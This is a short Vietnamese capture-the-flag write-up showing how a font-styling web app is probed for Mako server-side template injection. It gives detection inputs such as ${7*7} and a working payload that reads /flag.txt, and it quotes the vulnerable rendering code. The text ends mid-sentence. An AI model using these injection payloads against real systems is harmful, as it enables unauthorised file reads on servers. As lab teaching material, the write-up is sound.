# Black Box

Chức năng: Điền text và server xuất ra các kiểu chữ khác nhau:

![alt text](image.png)

Ta nghĩ đến SSTI

Thử với: `${7*7}`

![alt text](image-1.png)

Xác nhận nó bị SSTI

Bây giờ cần biết nó loại nào

![alt text](image-2.png)

Test với `{{7*7}}`

![alt text](image-3.png)

Và với `${"z".join("ab")}`

![alt text](image-4.png)

Xác nhận nó bị Mako SSTI

Tìm kiếm payload khai thác Mako SSTI và đọc flag

`${open("/flag.txt").read()}`

![alt text](image-5.png)

# White box

Đoạn code 

```py
def generate_render(converted_fonts):
    result = '''
        <tr>
            <td>{0}</td>
        </tr>
        
        <tr>
            <td>{1}</td>
        </tr>
        
        <tr>
            <td>{2}</td>
        </tr>
        
        <tr>
            <td>{3}</td>
        </tr>

    '''.format(*converted_fonts)
    
    return Template(result).render()
```

![alt text](image-6.png)

Và vị trí file flag